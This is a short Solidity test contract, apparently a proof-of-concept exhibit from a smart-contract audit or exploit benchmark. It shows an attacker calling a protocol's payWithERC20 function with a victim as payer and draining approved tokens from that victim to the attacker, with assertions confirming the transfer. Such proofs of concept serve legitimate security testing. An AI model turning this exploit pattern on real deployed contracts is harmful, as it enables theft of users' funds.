// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_277_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        // Non-whitelisted token: setUp never adds mockToken to paymentAddressesMp.
        mockToken.mint(victim, 1_000e18);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 victimBefore = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not receive tokens");
        assertLt(mockToken.balanceOf(victim), victimBefore, "victim balance did not decrease");
    }
}
